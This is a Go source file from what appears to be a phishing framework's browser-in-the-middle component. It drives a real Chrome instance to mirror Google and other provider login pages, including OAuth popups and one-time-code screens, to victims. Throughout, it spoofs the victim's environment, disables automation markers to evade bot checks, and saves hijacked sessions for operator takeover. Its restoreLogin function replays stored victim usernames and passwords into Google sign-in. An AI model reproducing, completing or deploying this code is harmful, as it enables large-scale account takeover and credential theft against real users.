				if(orig){for(var k=0;k<rs.length;k++){try{if(orig.has(rs[k])){mapped=true;break;}}catch(e){}}}
				if(owner&&owner.tagName==="STYLE"&&!mapped&&!(dirty&&dirty.has(s))){
					var raw=owner.textContent||"";
					if(raw.trim()!==""){t=raw;}
				}
				if(!t){
					for(var j=0;j<rs.length;j++){
						var r2=rs[j],z="";
						if(orig){try{z=orig.get(r2)||"";}catch(e){}}
						if(!z){z=r2.cssText||"";}
						if(z){t+=z+"\n";}
					}
				}
				if(!t){continue;}
				if(s.href){out.push({u:s.href,t:t});}
				else{
					var idx=styles.indexOf(owner);
					if(idx>=0){out.push({i:idx,t:t});}
				}
			}catch(e){}
		}
		return JSON.stringify(out);
	})()`)
	var sheets []struct {
		U string `json:"u"`
		T string `json:"t"`
		I *int   `json:"i"`
	}
	if raw == "" || json.Unmarshal([]byte(raw), &sheets) != nil {
		return html
	}
	byURL := make(map[string]string, len(sheets))
	byStyle := make(map[int]string)
	for _, s := range sheets {
		if s.T == "" {
			continue
		}
		if s.U != "" {
			byURL[s.U] = s.T
		} else if s.I != nil && *s.I >= 0 {
			byStyle[*s.I] = s.T
		}
	}
	// CSS-in-JS (Fluent UI / Griffel and friends) inserts rules straight into a
	// <style> element's CSSOM; DOM.getOuterHTML only serializes the empty tag.
	// Mirror those rules back into the matching tag or the page arrives unstyled.
	if len(byStyle) > 0 {
		html = bitmApplyStyleTags(html, byStyle)
	}
	if len(byURL) == 0 {
		return html
	}
	base, _ := url.Parse(pageURL)
	resolve := func(href string) string {
		if u, err := url.Parse(href); err == nil {
			if base != nil {
				return base.ResolveReference(u).String()
			}
			return u.String()
		}
		return href
	}
	total := 0
	return bitmCSSRe.ReplaceAllStringFunc(html, func(tag string) string {
		hm := bitmHrefRe.FindStringSubmatch(tag)
		if hm == nil {
			return tag
		}
		key := resolve(hm[1])
		text, ok := byURL[key]
		if !ok {
			return tag
		}
		if total+len(text) > 2<<20 {
			return tag
		}
		total += len(text)
		return "<style>" + strings.ReplaceAll(text, "</style", "<\\/style") + "</style>"
	})
}

func bitmASCIIHasPrefixFold(s, p string) bool {
	if len(s) < len(p) {
		return false
	}
	for i := 0; i < len(p); i++ {
		a, b := s[i], p[i]
		if a >= 'A' && a <= 'Z' {
			a += 'a' - 'A'
		}
		if b >= 'A' && b <= 'Z' {
			b += 'a' - 'A'
		}
		if a != b {
			return false
		}
	}
	return true
}

func bitmTagEnd(s string, from int) int {
	var q byte
	for i := from; i < len(s); i++ {
		c := s[i]
		if q != 0 {
			if c == q {
				q = 0
			}
			continue
		}
		if c == '"' || c == '\'' {
			q = c
			continue
		}
		if c == '>' {
			return i + 1
		}
	}
	return -1
}

func bitmFindCloseTag(s, name string, from int) int {
	for i := from; i+len(name)+3 <= len(s); i++ {
		if s[i] != '<' || s[i+1] != '/' || !bitmASCIIHasPrefixFold(s[i+2:], name) {
			continue
		}
		c := s[i+2+len(name)]
		if c == '>' || c == ' ' || c == '\t' || c == '\r' || c == '\n' || c == '/' {
			return i
		}
	}
	return -1
}

// bitmApplyStyleTags replaces the contents of each real <style> element with
// the matching CSSOM text. It walks tags instead of using a regexp so a literal
// "<style>" inside a script or template cannot shift the index mapping.
func bitmApplyStyleTags(html string, byStyle map[int]string) string {
	var b strings.Builder
	b.Grow(len(html))
	last, idx := 0, 0
	changed := false
	for i := 0; i < len(html); {
		lt := strings.IndexByte(html[i:], '<')
		if lt < 0 {
			break
		}
		lt += i
		if strings.HasPrefix(html[lt:], "<!--") {
			end := strings.Index(html[lt+4:], "-->")
			if end < 0 {
				break
			}
			i = lt + 4 + end + 3
			continue
		}
		if lt+1 >= len(html) {
			break
		}
		if c := html[lt+1]; c == '!' || c == '?' || c == '/' {
			end := bitmTagEnd(html, lt+2)
			if end < 0 {
				break
			}
			i = end
			continue
		}
		j := lt + 1
		for j < len(html) {
			c := html[j]
			if (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') || c == '-' || c == ':' {
				j++
			} else {
				break
			}
		}
		if j == lt+1 {
			i = lt + 1
			continue
		}
		name := strings.ToLower(html[lt+1 : j])
		end := bitmTagEnd(html, j)
		if end < 0 {
			break
		}
		switch name {
		case "script", "textarea", "title", "xmp", "iframe", "noembed", "noframes", "noscript", "template":
			close := bitmFindCloseTag(html, name, end)
			if close < 0 {
				i = len(html)
				break
			}
			ce := strings.IndexByte(html[close:], '>')
			if ce < 0 {
				i = len(html)
				break
			}
			i = close + ce + 1
		case "style":
			close := bitmFindCloseTag(html, "style", end)
			if close < 0 {
				i = len(html)
				break
			}
			ce := strings.IndexByte(html[close:], '>')
			if ce < 0 {
				i = len(html)
				break
			}
			if text, ok := byStyle[idx]; ok {
				b.WriteString(html[last:end])
				b.WriteString(strings.ReplaceAll(text, "</style", "<\\/style"))
				last = close
				changed = true
			}
			idx++
			i = close + ce + 1
		default:
			i = end
		}
	}
	if !changed {
		return html
	}
	b.WriteString(html[last:])
	return b.String()
}

const bitmSnapLimit = 8 << 20

// bitmCSSHookJS runs before page scripts and remembers the original text of
// every rule inserted through CSSOM. Chromium's cssText serializer turns a
// shorthand containing var() into pending-substitution longhands that print as
// empty ("border-top-style: ; border-top-width: ;"), so re-serializing the
// CSSOM in the mirror silently drops e.g. the border around Microsoft's OTP
// inputs.
const bitmCSSHookJS = `(function(){
  try{
    if(window.__bmCSSText) return;
    var orig=CSSStyleSheet.prototype.insertRule;
    var map=new WeakMap(),dirty=new WeakSet();
    window.__bmCSSText=map;
    window.__bmCSSDirty=dirty;
    CSSStyleSheet.prototype.insertRule=function(rule,index){
      var i=orig.apply(this,arguments);
      try{
        dirty.add(this);
        var r=this.cssRules[i];
        if(r) map.set(r,String(rule));
      }catch(e){}
      return i;
    };
  }catch(e){}
})()`

// mirrorHTML turns the remote document into something safe to inject: an
// absolute base for the vendor's CSS and images, and a size cap. Scripts are
// left in the markup — the viewer parses the document and drops them there,
// which is reliable; a regex over the string eats tags when a script body
// contains "</script>" in a string.
func bitmMirrorHTML(html, pageURL string) string {
	origin := ""
	if u, err := url.Parse(pageURL); err == nil && u.Scheme != "" {
		origin = u.Scheme + "://" + u.Host + "/"
	}
	html = bitmBaseRe.ReplaceAllString(html, "")
	html = bitmRefreshRe.ReplaceAllString(html, "")
	// color-scheme keeps the page consistent with the remote: the snapshot was
	// rendered light, and without the declaration Chrome's auto-dark mangles it
	head := `<meta name="color-scheme" content="light">`
	if origin != "" {
		head += `<base href="` + origin + `">`
	}
	if loc := bitmHeadRe.FindStringIndex(html); loc != nil {
		html = html[:loc[1]] + head + html[loc[1]:]
	}
	if len(html) > bitmSnapLimit {
		html = html[:bitmSnapLimit]
	}
	return html
}

const bitmChildSnapJS = `(function(){
	try{
		var root=document.documentElement;
		if(!root) return "0";
		var c=root.cloneNode(true);
		var srcs=document.querySelectorAll("input,textarea,select");
		var dsts=c.querySelectorAll("input,textarea,select");
		for(var i=0;i<srcs.length;i++){
			var s=srcs[i], d=dsts[i];
			if(!d) continue;
			var tag=s.tagName;
			if(tag==="INPUT"){
				var tp=(s.type||"text").toLowerCase();
				if(tp==="checkbox"||tp==="radio"){ if(s.checked) d.setAttribute("checked",""); else d.removeAttribute("checked"); }
				else if(tp!=="file"){ d.setAttribute("value", s.value||""); }
			} else if(tag==="TEXTAREA"){
				d.textContent=s.value||"";
			} else if(tag==="SELECT"){
				for(var j=0;j<s.options.length && j<d.options.length;j++){
					if(s.options[j] && s.options[j].selected) d.options[j].setAttribute("selected","");
					else if(d.options[j]) d.options[j].removeAttribute("selected");
				}
			}
		}
		var styleSrc=document.querySelectorAll("style"), styleDst=c.querySelectorAll("style");
		for(var si=0;si<styleSrc.length && si<styleDst.length;si++){
			try{
				var st=styleSrc[si].sheet;
				if(!(styleSrc[si].textContent||"").trim() && st && st.cssRules && st.cssRules.length){
					var stxt="";
					for(var sj=0;sj<st.cssRules.length;sj++){ stxt+=st.cssRules[sj].cssText+"\n"; }
					if(stxt){ styleDst[si].textContent=stxt; }
				}
			}catch(e){}
		}
		var sheets={};
		for(var si=0;si<document.styleSheets.length;si++){
			var sh=document.styleSheets[si];
			try{
				var txt="", rr=sh.cssRules||[];
				for(var ri=0;ri<rr.length;ri++){ txt+=rr[ri].cssText+"\n"; }
				if(txt && sh.href){ sheets[sh.href]=txt; }
			}catch(e){}
		}
		var links=c.querySelectorAll('link[rel~="stylesheet"]');
		for(var li=0;li<links.length;li++){
			var lk=links[li], href=lk.getAttribute("href")||"";
			var abs=href;
			try{ abs=new URL(href, location.href).href; }catch(e){}
			var css=sheets[abs]||sheets[href];
			if(css){
				var st=document.createElement("style");
				st.textContent=css;
				lk.parentNode.replaceChild(st, lk);
			}
		}
		var junk=c.querySelectorAll('script, noscript, link[as=script], link[rel=modulepreload], meta[http-equiv], base');
		for(var jx=0;jx<junk.length;jx++){ if(junk[jx].parentNode) junk[jx].parentNode.removeChild(junk[jx]); }
		var all=c.querySelectorAll("*");
		for(var ai=0;ai<all.length;ai++){
			var el=all[ai], attrs=el.attributes;
			for(var k=attrs.length-1;k>=0;k--){
				var an=attrs[k].name||"";
				if(an.length>2 && an.slice(0,2).toLowerCase()==="on"){ el.removeAttribute(an); }
			}
		}
		var tg=c.querySelectorAll("[target]");
		for(var ti=0;ti<tg.length;ti++){ tg[ti].removeAttribute("target"); }
		return JSON.stringify({u:location.href||"", t:document.title||"", h:c.outerHTML});
	}catch(e){ return "0"; }
})()`

// collectChildFrames serializes visible child iframes into inert HTML the
// viewer can mount as same-origin srcdoc frames. It also returns a combined
// signature so a change inside a frame triggers a new snapshot.
func (b *BitmSession) collectChildFrames() ([]bitmMirrorFrame, string) {
	infos := b.frameInfos()
	if len(infos) == 0 {
		return nil, ""
	}
	h := sha256.New()
	frames := make([]bitmMirrorFrame, 0, len(infos))
	for _, info := range infos {
		if info.W < 16 || info.H < 16 {
			continue
		}
		if info.OX+info.W <= 0 || info.OY+info.H <= 0 {
			continue
		}
		v, err := b.evalFrame(info.FrameID, bitmChildSnapJS, false)
		if err != nil || v == "" || v == "0" {
			continue
		}
		var out struct {
			U string `json:"u"`
			T string `json:"t"`
			H string `json:"h"`
		}
		if json.Unmarshal([]byte(v), &out) != nil || strings.TrimSpace(out.H) == "" {
			continue
		}
		u := out.U
		if u == "" {
			u = info.URL
		}
		html := bitmMirrorHTML(out.H, u)
		sum := sha256.Sum256([]byte(html))
		key := fmt.Sprintf("%x", sum[:8])
		frames = append(frames, bitmMirrorFrame{Index: info.IframeIndex, URL: u, HTML: html, Key: key, Sig: key})
		fmt.Fprintf(h, "%d|%s|%s|", info.IframeIndex, u, key)
	}
	if len(frames) == 0 {
		return nil, ""
	}
	sum := h.Sum(nil)
	return frames, fmt.Sprintf("%x", sum[:8])
}

// pushSnapshot captures the live DOM and hands it to the viewers. It is also
// the step boundary: a new URL means the login moved on.
func (b *BitmSession) pushSnapshot() {
	b.snapMu.Lock()
	if b.frozen {
		b.snapMu.Unlock()
		return
	}
	if b.snapBusy {
		b.snapMu.Unlock()
		return
	}
	b.snapBusy = true
	b.snapMu.Unlock()
	defer func() {
		b.snapMu.Lock()
		b.snapBusy = false
		b.snapMu.Unlock()
	}()

	// Cast only for operator takeover sessions (restored) or phishlets that
	// explicitly opt into cast. Normal Google lure visits and dynamic provider
	// portals stay on the DOM mirror: native caret, responsive layout and
	// reliable button clicks. b.takeover is set for every google session to
	// keep its profile resumable, so it must be paired with restored to mean
	// "operator takeover".
	castMode := (b.takeover && b.restored && !b.dynamic) || (b.pl != nil && b.pl.bitmCast)
	if castMode {
		b.startCast()
	}
	scroll := `window.scrollTo(0,0);`
	if castMode {
		scroll = "" // pixel mode: scrolling is the visitor's own
	}
	meta := b.evalJSON(`(function(){document.querySelectorAll('a[target]').forEach(function(a){a.removeAttribute('target')});` +
		scroll + `var bs=document.body?getComputedStyle(document.body):null;` +
		`return JSON.stringify({u:location.href,t:document.title,` +
		`d:bs?bs.display:"",v:bs?bs.visibility:"",z:document.querySelectorAll('.zero-opacity').length,` +
		`n:document.querySelectorAll('input').length,e:document.querySelectorAll('*').length,f:document.querySelectorAll('iframe').length,l:document.body?document.body.innerText.length:0,` +
		`x:document.body?document.body.innerText.slice(0,600):""})})()`)
	if meta == "" {
		log.Debug("bitm: snapshot: no meta")
		if !b.httpMode {
			b.startCast()
		}
		return
	}
	var metaOut struct {
		U string `json:"u"`
		T string `json:"t"`
		D string `json:"d"`
		V string `json:"v"`
		Z int    `json:"z"`
		N int    `json:"n"`
		E int    `json:"e"`
		F int    `json:"f"`
		L int    `json:"l"`
		X string `json:"x"`
	}
	if json.Unmarshal([]byte(meta), &metaOut) != nil || metaOut.U == "" || metaOut.U == "about:blank" {
		log.Debug("bitm: snapshot: bad meta %q", meta)
		return
	}
	b.autoTick(metaOut.U, metaOut.X)
	if castMode {
		// keep URL/text fresh for step tracking and auto rules; no DOM snapshot
		b.snapMu.Lock()
		b.lastURL, b.lastText = metaOut.U, metaOut.X
		b.snapMu.Unlock()
		if b.takeover && b.userDataDir != "" && strings.HasPrefix(metaOut.U, "https://") {
			_ = os.WriteFile(filepath.Join(b.userDataDir, "bitm-last-url.txt"), []byte(metaOut.U), 0o600)
		}
		if metaOut.T != "" {
			b.broadcast(map[string]any{"t": "title", "v": metaOut.T})
		}
		return
	}
	go b.maybeSolveSlider()
	frames, childSig := b.collectChildFrames()
	sig := fmt.Sprintf("%s|%d|%d|%d|%d|%s|%s|%s|%d", metaOut.U, metaOut.N, metaOut.E, metaOut.F, metaOut.L, childSig, metaOut.D, metaOut.V, metaOut.Z)
	if !b.httpMode && strings.Contains(metaOut.U, "/challenge/recaptcha") {
		b.startCast()
	} else {
		b.stopCast()
	}
	if sig == b.lastSig {
		return
	}

	root, err := b.request("DOM.getDocument", map[string]any{"depth": 0}, 10*time.Second)
	if err != nil {
		log.Debug("bitm: snapshot: getDocument: %v", err)
		b.startCast()
		return
	}
	var doc struct {
		Root struct {
			NodeID int `json:"nodeId"`
		} `json:"root"`
	}
	if json.Unmarshal(root, &doc) != nil || doc.Root.NodeID == 0 {
		return
	}

	raw, err := b.request("DOM.getOuterHTML", map[string]any{
		"nodeId": doc.Root.NodeID, "includeShadowTree": "all",
	}, 20*time.Second)
	if err != nil {
		raw, err = b.request("DOM.getOuterHTML", map[string]any{"nodeId": doc.Root.NodeID}, 20*time.Second)
	}
	if err != nil {
		b.startCast()
		return
	}
	var out struct {
		HTML string `json:"outerHTML"`
	}
	if json.Unmarshal(raw, &out) != nil || out.HTML == "" {
		return
	}

	html := b.inlineStyles(bitmMirrorHTML(out.HTML, metaOut.U), metaOut.U)
	log.Debug("bitm: snap raw=%d out=%d styles=%d", len(out.HTML), len(html), strings.Count(out.HTML, "<style"))
	b.snapMu.Lock()
	b.snap, b.frames, b.lastURL, b.lastText, b.lastSig = html, frames, metaOut.U, metaOut.X, sig
	b.seq++
	b.snapMu.Unlock()
	if b.takeover && b.userDataDir != "" {
		pv := bitmPreview{HTML: html, URL: metaOut.U, Frames: frames}
		if raw, err := json.Marshal(pv); err == nil {
			_ = os.WriteFile(filepath.Join(b.userDataDir, "bitm-snapshot.json"), raw, 0o600)
		}
	}
	b.broadcast(map[string]any{"t": "page", "u": metaOut.U, "h": html, "frames": frames})
}

// startCast falls back to pixel streaming for the current page. It is used when
// the DOM cannot be captured and, deliberately, on provider challenge pages:
// those live in cross-origin iframes where a mirrored click is unreliable.
func (b *BitmSession) screencastParams() map[string]any {
	mw, mh := bitmWidth, bitmHeight
	if b.vw > mw {
		mw = b.vw
	}
	if b.vh > mh {
		mh = b.vh
	}
	return map[string]any{
		"format": "jpeg", "quality": 85,
		"maxWidth": mw, "maxHeight": mh,
		"everyNthFrame": 2,
	}
}

func (b *BitmSession) startCast() {
	sid := b.session()
	if sid == "" || b.frameConn() == nil {
		// The browser/page target is not attached yet. Do not flip castOn here:
		// callers such as the restored-takeover path invoke pushSnapshot before
		// start() finishes dialing, and marking the cast active early would make
		// every later attempt a no-op, leaving the viewer on a black canvas.
		return
	}
	b.snapMu.Lock()
	already := b.castOn && b.castSess == sid
	b.castOn = true
	b.castSess = sid
	b.snapMu.Unlock()
	if already {
		return
	}
	log.Debug("bitm: screencast on")
	b.call("Page.startScreencast", b.screencastParams())
	b.broadcast(map[string]any{"t": "cast"})
}

func (b *BitmSession) stopCast() {
	b.snapMu.Lock()
	if !b.castOn {
		b.snapMu.Unlock()
		return
	}
	b.castOn = false
	b.castSess = ""
	b.snapMu.Unlock()
	b.call("Page.stopScreencast", nil)
	b.broadcast(map[string]any{"t": "mirror"})
}

// waitReady blocks until the document has content, has left Google's "Loading"
// splash and has stylesheets, so the first snapshot is the real page and not a
// half-initialised one.
func (b *BitmSession) waitReady() {
	for i := 0; i < 48; i++ {
		st := b.evalJSON(`(function(){var t=(document.body&&document.body.innerText)||"";` +
			`return document.readyState+"|"+(t.slice(0,7)==="Loading"?"1":"0")+"|"+document.styleSheets.length})()`)
		p := strings.Split(st, "|")
		if len(p) == 3 && p[2] != "0" && p[1] == "0" && (p[0] == "interactive" || p[0] == "complete") {
			select {
			case <-b.done:
				return
			case <-time.After(400 * time.Millisecond):
			}
			return
		}
		select {
		case <-b.done:
			return
		case <-time.After(250 * time.Millisecond):
		}
	}
}

func (b *BitmSession) run() {
	defer b.close()
	log.Debug("bitm: run restored=%v url=%s", b.restored, bitmRedactURL(b.startURL()))

	if err := b.launch(); err != nil {
		log.Error("bitm: launch: %v", err)
		b.broadcast(map[string]any{"t": "err", "m": "The browser could not be started."})
		return
	}

	var browserWS string
	{
		var err error
		browserWS, err = b.waitDevTools(45 * time.Second)
		if err != nil && b.restored {
			log.Debug("bitm: restored devtools wait retry: %v", err)
			browserWS, err = b.waitDevTools(30 * time.Second)
		}
		if err != nil {
			log.Error("bitm: devtools: %v", err)
			b.broadcast(map[string]any{"t": "err", "m": "The browser did not start in time."})
			return
		}
	}

	var page *websocket.Conn
	var err error
	for attempt := 0; attempt < 8; attempt++ {
		if attempt > 0 && b.restored {
			// DevToolsActivePort may have belonged to the previous Chrome
			// instance. Re-read it so a stale port is not used forever.
			if ws2, werr := b.waitDevTools(5 * time.Second); werr == nil {
				browserWS = ws2
			}
		}
		page, err = b.dialPage(browserWS)
		if err == nil {
			break
		}
		if !b.restored || attempt == 7 {
			log.Error("bitm: devtools: %v", err)
			b.broadcast(map[string]any{"t": "err", "m": "The browser did not expose a page."})
			return
		}
		log.Debug("bitm: restored dialPage retry %d: %v", attempt+1, err)
		select {
		case <-b.done:
			return
		case <-time.After(2500 * time.Millisecond):
		}
	}
	b.page = page

	b.call("Page.enable", nil)
	b.installCSSHook()
	log.Debug("bitm: profile sel=%d auto=%d", len(b.pl.bitmSelectors), len(b.pl.bitmAuto))
	b.call("Network.enable", nil)
	b.prepareDynamicProvider()
	b.call("DOM.enable", nil)
	b.call("CSS.enable", nil)
	// provider popups (Google's OAuth window is the main one) arrive as new page
	// targets; discovery lets the mirror follow them and come back. Do NOT turn
	// on Target.setAutoAttach here: in headful Chrome it suspends window.open(),
	// which leaves every popup as an empty about:blank window. We attach to a
	// popup ourselves once its URL is known (switchPopup -> attachTo).
	b.callBrowser("Target.setDiscoverTargets", map[string]any{"discover": true})
	// TMP b.call("Page.addScriptToEvaluateOnNewDocument", map[string]any{"source": bitmSpoofJS})
	if b.hasEnv() {
		b.applyPendingEnv()
	} else {
		b.setViewport(bitmWidth, bitmHeight)
		go func() {
			select {
			case <-b.envIn:
			case <-b.done:
				return
			case <-time.After(4 * time.Second):
			}
			b.navigate()
		}()
	}
	b.broadcast(map[string]any{"t": "ready"})
	go func() {
		b.waitReady()
		b.pushSnapshot()
	}()
	if b.restored {
		go b.restoreLogin()
	}
	go b.snapLoop()

	t := time.NewTicker(2 * time.Second)
	defer t.Stop()
	for {
		select {
		case <-b.done:
			return
		case <-t.C:
			b.poll()
		}
	}
}

func (b *BitmSession) navigateTo(raw string) {
	if raw == "" {
		return
	}
	for i := 0; i < 40; i++ {
		if b.page != nil && b.session() != "" {
			log.Debug("bitm takeover: navigateTo %s", bitmRedactURL(raw))
			_, _ = b.request("Page.navigate", map[string]any{"url": raw}, 15*time.Second)
			return
		}
		select {
		case <-b.done:
			return
		case <-time.After(500 * time.Millisecond):
		}
	}
}

// restoreLogin re-authenticates a restored takeover session if Google expired
// its cookies while Chrome was closed. The saved victim credentials are used
// once; a provider 2FA prompt, when present, is left for the operator.
func (b *BitmSession) restoreLogin() {
	if !b.restored || b.dynamic {
		return
	}
	for i := 0; i < 12; i++ {
		select {
		case <-b.done:
			return
		case <-time.After(1500 * time.Millisecond):
		}
		if b.evalJSON(`document.querySelector('#identifierId')!==null`) == "1" {
			if b.restoreUser != "" {
				b.setField("#identifierId", b.restoreUser)
				b.pressNext()
			}
			return
		}
		if b.evalJSON(`document.querySelector('input[type=password]')!==null`) == "1" {
			if b.restorePass != "" {
				b.setPassword(b.restorePass)
				b.pressNext()
			}
			return
		}
	}
}

func (b *BitmSession) startURL() string {
	if b.restored && b.restoreURL != "" {
		return b.restoreURL
	}
	if b.providerURL != "" {
		return b.providerURL
	}
	if b.restored && b.pl != nil && b.pl.Name == "google" {
		return "https://myaccount.google.com/"
	}
	if b.pl != nil && b.pl.login.domain != "" {
		p := b.pl.login.path
		if p == "" {
			p = "/"
		}
		if b.pl.Name == "google" && b.startQuery != "" {
			// accounts.google.com/ ignores Email= and redirects to ServiceLogin;
			// the ServiceLogin endpoint honours the prefill parameter directly.
			p = "/ServiceLogin"
		}
		u := "https://" + b.pl.login.domain + p
		if b.startQuery != "" {
			u += "?" + b.startQuery
		}
		return u
	}
	return "https://accounts.google.com/"
}

func (b *BitmSession) launch() error {
	bin := bitmChromePath()
	if bin == "" {
		return fmt.Errorf("chrome binary not found")
	}
	if b.userDataDir == "" {
		b.userDataDir = filepath.Join(os.TempDir(), "bitm-chrome-"+b.token)
	}
	if err := os.MkdirAll(b.userDataDir, 0o700); err != nil {
		return err
	}
	if b.takeover {
		// A killed/crashed previous Chrome leaves singleton symlinks pointing at
		// the old host/PID; Chrome then refuses to start in the restored profile.
		for _, n := range []string{"SingletonLock", "SingletonCookie", "SingletonSocket"} {
			_ = os.RemoveAll(filepath.Join(b.userDataDir, n))
		}
	}

	args := []string{
		"--remote-debugging-port=0",
		"--remote-allow-origins=*",
		"--user-data-dir=" + b.userDataDir,
		"--no-sandbox",
		"--no-first-run",
		"--no-default-browser-check",
		// Xvfb has no window manager, so the window is never "focused" and CDP
		// mouse events can arrive without transient activation; the blocker would
		// then swallow every provider popup (Google's OAuth window).
		"--disable-popup-blocking",
		"--disable-dev-shm-usage",
		"--disable-extensions",
		"--disable-sync",
		"--disable-background-networking",
		"--disable-background-timer-throttling",
		"--disable-backgrounding-occluded-windows",
		"--disable-renderer-backgrounding",
		"--disable-features=Translate,TranslateUI,MediaRouter,OptimizationHints",
		"--disable-blink-features=AutomationControlled",
		"--js-flags=--max-old-space-size=256",
		"--renderer-process-limit=1",
		"--disk-cache-size=33554432",
		"--metrics-recording-only",
		"--mute-audio",
		"--hide-scrollbars",
		"--force-device-scale-factor=1",
		"--window-size=1280,800",
		"--lang=en-US",
		"--user-agent=Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36",
		"about:blank",
	}
	b.cmd = exec.Command(bin, args...)
	b.cmd.SysProcAttr = bitmSysProcAttr()
	// prefer a real window when a virtual display exists: headful Chrome scores
	// better with bot checks than headless
	if _, err := os.Stat("/tmp/.X11-unix/X99"); err == nil && os.Getenv("BITM_HEADLESS") == "" {
		b.cmd.Env = append(os.Environ(), "DISPLAY=:99")
		b.cmd.Args = append(b.cmd.Args, "--disable-gpu")
	} else {
		b.cmd.Args = append(b.cmd.Args, "--headless=new")
	}
	// keep the browser's egress consistent with the engine's upstream proxy, so
	// Google's IP geolocation matches the proxy's country. Chrome cannot take
	// credentials on the command line, so authenticated proxies are skipped.
	if pc := b.mgr.p.cfg.proxyConfig; pc != nil && pc.Enabled && pc.Username == "" && pc.Address != "" {
		scheme := pc.Type
		if scheme == "" {
			scheme = "http"
		}
		b.cmd.Args = append(b.cmd.Args, fmt.Sprintf("--proxy-server=%s://%s:%d", scheme, pc.Address, pc.Port))
	}
	stderr, err := b.cmd.StderrPipe()
	if err != nil {
		return err
	}
	if stdout, err := b.cmd.StdoutPipe(); err == nil {
		go io.Copy(io.Discard, stdout)
	}
	if err := b.cmd.Start(); err != nil {
		return err
	}
	// if the session was closed while Chrome was starting, nothing else would
	// ever kill it
	go func(cmd *exec.Cmd) {
		<-b.done
		if cmd.Process != nil && cmd.ProcessState == nil {
			bitmKillProcess(cmd)
		}
	}(b.cmd)
	go func() { _, _ = io.Copy(io.Discard, stderr) }()
	return nil
}

// waitDevTools reads the chosen debugging port from the profile rather than
// scraping stderr: recent Chrome builds do not always print the listen URL.
func (b *BitmSession) waitDevTools(timeout time.Duration) (string, error) {
	path := filepath.Join(b.userDataDir, "DevToolsActivePort")
	deadline := time.Now().Add(timeout)
	for time.Now().Before(deadline) {
		if data, err := os.ReadFile(path); err == nil {
			lines := strings.Split(strings.TrimSpace(string(data)), "\n")
			if len(lines) > 0 && strings.TrimSpace(lines[0]) != "" {
				ws := "ws://127.0.0.1:" + strings.TrimSpace(lines[0])
				if len(lines) > 1 && strings.HasPrefix(strings.TrimSpace(lines[1]), "/") {
					ws += strings.TrimSpace(lines[1])
				}
				return ws, nil
			}
		}
		select {
		case <-b.done:
			return "", fmt.Errorf("closed")
		case <-time.After(100 * time.Millisecond):
		}
	}
	return "", fmt.Errorf("devtools port not ready")
}

// dialPage attaches to the browser endpoint and creates its own page target.
// Going through /json/list is timing dependent: right after launch there may be
// no page yet, and /json/new occasionally answers without a ws url.
func (b *BitmSession) dialPage(browserWS string) (*websocket.Conn, error) {
	conn, _, err := websocket.DefaultDialer.Dial(browserWS, nil)
	if err != nil {
		return nil, err
	}
	b.page = conn
	// the reader has to be running before the first browser-level command,
	// otherwise the response is never collected
	go b.readCDP(conn)

	res, err := b.requestBrowser("Target.createTarget", map[string]any{"url": "about:blank"}, 10*time.Second)
	if err != nil {
		return conn, err
	}
	var created struct {
		TargetID string `json:"targetId"`
	}
	if json.Unmarshal(res, &created) != nil || created.TargetID == "" {
		return conn, fmt.Errorf("createTarget failed")
	}
	res, err = b.requestBrowser("Target.attachToTarget", map[string]any{
		"targetId": created.TargetID, "flatten": true,
	}, 10*time.Second)
	if err != nil {
		return conn, err
	}
	var at struct {
		SessionID string `json:"sessionId"`
	}
	if json.Unmarshal(res, &at) != nil || at.SessionID == "" {
		return conn, fmt.Errorf("attachToTarget failed")
	}
	b.setSession(at.SessionID)
	b.tgtMu.Lock()
	b.targetID = created.TargetID
	b.tgtMu.Unlock()
	return conn, nil
}

// attachTo attaches a flat session to an existing page target and makes it the
// one the mirror drives.
func (b *BitmSession) attachTo(targetID string) bool {
	res, err := b.requestBrowser("Target.attachToTarget", map[string]any{
		"targetId": targetID, "flatten": true,
	}, 10*time.Second)
	if err != nil {
		log.Debug("bitm: attach %s: %v", targetID, err)
		return false
	}
	var at struct {
		SessionID string `json:"sessionId"`
	}
	if json.Unmarshal(res, &at) != nil || at.SessionID == "" {
		log.Debug("bitm: attach %s: no session (%s)", targetID, string(res))
		return false
	}
	b.useSession(at.SessionID)
	b.tgtMu.Lock()
	b.targetSess[targetID] = at.SessionID
	b.tgtMu.Unlock()
	return true
}

// installCSSHook installs the early CSSOM recorder in the current document and
// in every document loaded by this page target.
func (b *BitmSession) installCSSHook() {
	b.call("Page.addScriptToEvaluateOnNewDocument", map[string]any{"source": bitmCSSHookJS})
	_ = b.eval(bitmCSSHookJS)
}

// useSession makes an attached page session the one the mirror drives and puts
// the per-session domains and emulation in place.
func (b *BitmSession) useSession(sess string) {
	b.setSession(sess)
	b.call("Page.enable", nil)
	b.installCSSHook()
	b.call("Network.enable", nil)
	b.call("DOM.enable", nil)
	b.call("CSS.enable", nil)
	w, h := b.vw, b.vh
	if w <= 0 || h <= 0 {
		w, h = bitmWidth, bitmHeight
	}
	b.setViewport(w, h)
	// a popup is a fresh target with its own emulation; give it the victim's
	// environment too, not just the opener's
	b.envMu.Lock()
	le := b.lastEnv
	b.envMu.Unlock()
	if le != nil {
		b.applyEnvNow(le)
	}
	b.call("Page.bringToFront", nil)
	// a screencast is per page session; a popup or return to the opener needs
	// its own stream
	b.snapMu.Lock()
	castOn := b.castOn
	b.snapMu.Unlock()
	if castOn {
		b.call("Page.startScreencast", b.screencastParams())
	}
}

// adoptPopup mirrors a page target that the provider opened itself (an OAuth
// popup) using the session auto-attach already created. The opener session is
// remembered and restored when the popup goes away.
func (b *BitmSession) adoptPopup(sess, targetID, pageURL, openerID string) {
	b.popMu.Lock()
	defer b.popMu.Unlock()
	b.adoptPopupLocked(sess, targetID, pageURL, openerID)
}

func (b *BitmSession) adoptPopupLocked(sess, targetID, pageURL, openerID string) {
	if targetID == "" || sess == "" || openerID == "" {
		return
	}
	b.tgtMu.Lock()
	if targetID == b.targetID {
		b.tgtMu.Unlock()
		return
	}
	curT, curS := b.targetID, b.session()
	b.targetPrev, b.targetID, b.sessPrev = curT, targetID, curS
	b.tgtMu.Unlock()
	b.useSession(sess)
	log.Debug("bitm: popup %s -> %s", targetID, pageURL)
	b.broadcast(map[string]any{"t": "popup", "on": true})
	go b.burst()
}

// dropPopup returns the mirror to the opener when the popup session goes away.
func (b *BitmSession) dropPopup(sess string) {
	b.popMu.Lock()
	defer b.popMu.Unlock()
	b.tgtMu.Lock()
	if sess == "" || sess != b.session() {
		b.tgtMu.Unlock()
		return
	}
	prevT, prevS := b.targetPrev, b.sessPrev
